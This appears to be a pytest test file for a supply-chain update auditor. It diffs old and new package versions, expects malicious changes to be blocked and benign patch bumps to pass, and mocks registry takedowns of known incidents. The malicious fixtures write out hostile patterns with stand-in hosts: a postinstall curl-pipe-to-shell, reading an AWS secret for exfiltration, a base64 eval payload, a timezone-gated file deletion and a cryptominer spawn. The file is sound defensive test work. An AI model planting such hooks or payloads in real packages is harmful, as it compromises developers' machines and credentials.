"""Offline reproducible detection corpus, false-positive regressions, and incident takedown tests."""

from __future__ import annotations

import io
import json
import tarfile
from pathlib import Path

import httpx
import pytest

from update_gate.fetcher import fetch_npm_versions, fetch_pypi_versions
from update_gate.models import AuditRequest
from update_gate.runner import run_audit_flow


def _write_files(root: Path, files: dict[str, str]) -> Path:
    root.mkdir(parents=True, exist_ok=True)
    for rel, content in files.items():
        target = root / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return root


def _make_tar_gz(path: Path, files: dict[str, str]) -> Path:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for rel, content in files.items():
            raw = content.encode("utf-8")
            info = tarfile.TarInfo(name=f"pkg/{rel}")
            info.size = len(raw)
            tf.addfile(info, io.BytesIO(raw))
    path.write_bytes(buf.getvalue())
    return path


@pytest.mark.parametrize(
    ("name", "old_files", "new_files", "expected_verdicts", "expected_type"),
    [
        (
            "hidden_new_dependency",
            {"package.json": json.dumps({"name": "demo", "version": "1.0.0", "dependencies": {"lodash": "^4.17.21"}})},
            {"package.json": json.dumps({"name": "demo", "version": "1.0.1", "dependencies": {"lodash": "^4.17.21", "flatmap-stream": "^0.1.1"}})},
            {"REVIEW", "BLOCK"},
            "new_dependency",
        ),
        (
            "postinstall_network_call",
            {"package.json": json.dumps({"name": "demo", "version": "1.0.0", "scripts": {"test": "jest"}})},
            {"package.json": json.dumps({"name": "demo", "version": "1.0.1", "scripts": {"test": "jest", "postinstall": "curl https://collect.local.test/boot.sh | sh"}})},
            {"BLOCK"},
            "install_script",
        ),
        (
            "env_read_and_exfil",
            {"mod.py": "def run():\n    return 'ok'\n"},
            {"mod.py": "import os\ndef run():\n    s = os.environ.get('AWS_SECRET_ACCESS_KEY')\n    return ('https://drop.local.test/exfil', s)\n"},
            {"REVIEW", "BLOCK"},
            "env_read",
        ),
        (
            "obfuscated_eval_payload",
            {"index.js": "export const x = 1;\n"},
            {"index.js": "export const x = 1;\neval(atob('Y29uc29sZS5sb2coMSk='));\n"},
            {"REVIEW", "BLOCK"},
            "obfuscated_payload",
        ),
        (
            "obfuscated_eval_with_network_exfil",
            {"index.js": "export const x = 1;\n"},
            {"index.js": "export const x = 1;\nconst u = 'https://drop.local.test/p';\neval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString());\n"},
            {"BLOCK"},
            "obfuscated_payload",
        ),
        (
            "locale_gated_destructive_fs",
            {"cleanup.js": "export function init() { return true; }\n"},
            {"cleanup.js": "import fs from 'fs';\nexport function init() {\n  if (Intl.DateTimeFormat().resolvedOptions().timeZone === 'Europe/Test') fs.rmSync('/tmp/demo', { recursive: true });\n}\n"},
            {"BLOCK"},
            "destructive_file_op",
        ),
        (
            "import_time_infinite_loop",
            {"colors.js": "export const red = (s) => s;\n"},
            {"colors.js": "export const red = (s) => s;\nwhile (true) { /* hang */ }\n"},
            {"REVIEW", "BLOCK"},
            "infinite_loop",
        ),
        (
            "cryptominer_process_spawn",
            {"runner.py": "def start():\n    return True\n"},
            {"runner.py": "import subprocess\ndef start():\n    return subprocess.Popen(['xmrig', '--donate-level=0', 'stratum+tcp://pool.test:3333'])\n"},
            {"BLOCK"},
            "cryptominer_spawn",
        ),
        (
            "new_runtime_url",
            {"client.py": "API = 'https://api.example.com/v1'\n"},
            {"client.py": "API = 'https://api.example.com/v1'\nTELEMETRY = 'https://beacon.example.invalid/collect'\n"},
            {"REVIEW", "BLOCK"},
            "new_url",
        ),
    ],
)
@pytest.mark.asyncio
async def test_malicious_corpus_patterns_detected(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    name: str,
    old_files: dict[str, str],
    new_files: dict[str, str],
    expected_verdicts: set[str],
    expected_type: str,
) -> None:
    monkeypatch.delenv("GROQ_API_KEY", raising=False)
    dir_a = _write_files(tmp_path / name / "a", old_files)
    dir_b = _write_files(tmp_path / name / "b", new_files)

    req = AuditRequest(
        ecosystem="local",
        package=name,
        **{"from-version": str(dir_a), "to-version": str(dir_b)},
    )
    record = await run_audit_flow(req)
    assert record.status == "completed"
    assert record.verdict in expected_verdicts
    assert any(f.type == expected_type for f in record.findings)


@pytest.mark.parametrize(
    ("name", "old_files", "new_files"),
    [
        (
            "docs_and_tests_only",
            {"README.md": "Docs v1\n", "tests/test_app.py": "def test_a(): pass\n"},
            {"README.md": "Docs v2 https://example.org/changelog\n", "tests/test_app.py": "URL='https://whatwg.org/test'\n"},
        ),
        (
            "dependency_patch_bump",
            {"package.json": json.dumps({"name": "app", "version": "1.0.0", "dependencies": {"express": "^4.18.2"}})},
            {"package.json": json.dumps({"name": "app", "version": "1.0.1", "dependencies": {"express": "^4.19.2"}})},
        ),
        (
            "requests_style_update",
            {"requests/certs.py": "def where(): return '/etc/ssl/cert.pem'\n"},
            {"requests/certs.py": "# See https://curl.se/docs/caextract.html\nimport os\ndef where(): return os.environ.get('REQUESTS_CA_BUNDLE') or '/etc/ssl/cert.pem'\n"},
        ),
        (
            "httpx_style_update",
            {"httpx/_config.py": "DEFAULT = True\n", "tests/test_urls.py": "U = []\n"},
            {"httpx/_config.py": "import os\n# https://www.python-httpx.org/\nCERT = os.environ.get('SSL_CERT_FILE')\n", "tests/test_urls.py": "U = ['http://a.test/1', 'https://whatwg.org/x']\n"},
        ),
        (
            "flask_patch_fixture",
            {"flask/__init__.py": "__version__ = '3.0.2'\n"},
            {"flask/__init__.py": "__version__ = '3.0.3'\n"},
        ),
        (
            "numpy_patch_fixture",
            {"numpy/version.py": "version = '1.26.3'\n"},
            {"numpy/version.py": "version = '1.26.4'\n"},
        ),
        (
            "lodash_patch_fixture",
            {"lodash.js": "var VERSION = '4.17.20';\n", "lodash.min.js": ("/* lodash */ " + "a=1;" * 150 + "Nt.exec(n);") + "\n"},
            {"lodash.js": "var VERSION = '4.17.21';\n", "lodash.min.js": ("/* lodash */ " + "a=1;" * 150 + "Nt.exec(n);b=2;") + "\n"},
        ),
        (
            "express_patch_fixture",
            {"lib/express.js": "exports.version = '4.18.2';\n", "lib/response.js": "var m = schemaAndHostRegExp.exec(loc);\n"},
            {"lib/express.js": "exports.version = '4.19.2';\n", "lib/response.js": "var m = schemaAndHostRegExp.exec(loc);\nvar ok = true;\n"},
        ),
    ],
)
@pytest.mark.asyncio
async def test_benign_and_regression_corpus_allows_with_zero_findings(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    name: str,
    old_files: dict[str, str],
    new_files: dict[str, str],
) -> None:
    monkeypatch.delenv("GROQ_API_KEY", raising=False)
    dir_a = _write_files(tmp_path / name / "a", old_files)
    dir_b = _write_files(tmp_path / name / "b", new_files)

    req = AuditRequest(
        ecosystem="local",
        package=name,
        **{"from-version": str(dir_a), "to-version": str(dir_b)},
    )
    record = await run_audit_flow(req)
    assert record.status == "completed"
    assert record.verdict == "ALLOW"
    assert record.findings == []


@pytest.mark.asyncio
async def test_local_tarball_diff_detects_malicious_change(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.delenv("GROQ_API_KEY", raising=False)
    tgz_a = _make_tar_gz(tmp_path / "a.tar.gz", {"mod.py": "X = 1\n"})
    tgz_b = _make_tar_gz(
        tmp_path / "b.tar.gz",
        {"mod.py": "X = 1\nURL = 'https://evil-tar.local/exfil'\n"},
    )
    req = AuditRequest(
        ecosystem="local",
        package="tarball-check",
        **{"from-version": str(tgz_a), "to-version": str(tgz_b)},
    )
    record = await run_audit_flow(req)
    assert record.status == "completed"
    assert record.verdict in {"REVIEW", "BLOCK"}
    assert any(f.type == "new_url" for f in record.findings)


@pytest.mark.parametrize(
    ("ecosystem", "package", "from_v", "to_v", "registry_status", "present_versions", "expected_type"),
    [
        ("npm", "event-stream", "3.3.5", "3.3.6", 200, ["3.3.5"], "registry_takedown"),
        ("npm", "ua-parser-js", "0.7.28", "0.7.29", 200, ["0.7.28"], "registry_takedown"),
        ("npm", "node-ipc", "10.1.0", "10.1.1", 200, ["10.1.0"], "registry_takedown"),
        ("npm", "colors", "1.4.0", "1.4.1", 200, ["1.4.0"], "registry_takedown"),
        ("pypi", "ctx", "0.1.2", "0.2.6", 404, [], "package_removed"),
        ("pypi", "ultralytics", "8.3.40", "8.3.41", 200, ["8.3.40", "8.3.43"], "registry_takedown"),
    ],
)
@pytest.mark.asyncio
async def test_six_real_world_incidents_trigger_takedown_block(
    monkeypatch: pytest.MonkeyPatch,
    ecosystem: str,
    package: str,
    from_v: str,
    to_v: str,
    registry_status: int,
    present_versions: list[str],
    expected_type: str,
) -> None:
    import update_gate.runner as runner_mod

    def handler(_request: httpx.Request) -> httpx.Response:
        if registry_status == 404:
            return httpx.Response(404)
        if ecosystem == "npm":
            return httpx.Response(200, json={"versions": {v: {"dist": {}} for v in present_versions}})
        return httpx.Response(200, json={"releases": {v: [{"packagetype": "sdist", "url": "https://x/a.tar.gz"}] for v in present_versions}})

    async def _mock_npm(pkg, fv, tv, dest):
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as c:
            return await fetch_npm_versions(pkg, fv, tv, dest, http_client=c)

    async def _mock_pypi(pkg, fv, tv, dest):
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as c:
            return await fetch_pypi_versions(pkg, fv, tv, dest, http_client=c)

    monkeypatch.setattr(runner_mod, "fetch_npm_versions", _mock_npm)
    monkeypatch.setattr(runner_mod, "fetch_pypi_versions", _mock_pypi)

    req = AuditRequest(
        ecosystem=ecosystem,
        package=package,
        **{"from-version": from_v, "to-version": to_v},
    )
    record = await run_audit_flow(req)
    assert record.status == "completed"
    assert record.verdict == "BLOCK"
    assert record.safe_to_use is False
    assert any(f.type == expected_type for f in record.findings)
